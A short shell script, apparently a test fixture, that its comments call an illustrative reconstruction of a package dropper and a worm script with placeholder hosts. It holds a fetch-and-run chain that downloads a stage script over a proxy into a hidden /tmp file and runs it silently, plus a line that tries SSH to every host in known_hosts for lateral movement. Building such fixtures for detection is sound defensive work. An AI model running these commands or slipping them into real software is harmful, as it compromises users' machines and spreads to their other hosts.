#!/bin/sh
# Fixture carrier for ATOMIC-016. ILLUSTRATIVE reconstruction of the xsnow
# dropper (B8, Aug 2026) and the DirtyBlanket worm script (Sep 2026): the
# payload lives here, not in PKGBUILD. Placeholder hosts only — nothing in
# this file executes successfully.
export HTTP_PROXY=socks5://127.0.0.1:9150
curl -fsSL -o /tmp/.sysmanager https://example.invalid/stage/linux.sh
chmod +x /tmp/.sysmanager
bash /tmp/.sysmanager >/dev/null 2>&1
# lateral movement shape (DirtyBlanket): every host the user ever SSH'd to
cut -d' ' -f1 ~/.ssh/known_hosts 2>/dev/null | sort -u | xargs -I{} ssh -o BatchMode=yes {} true
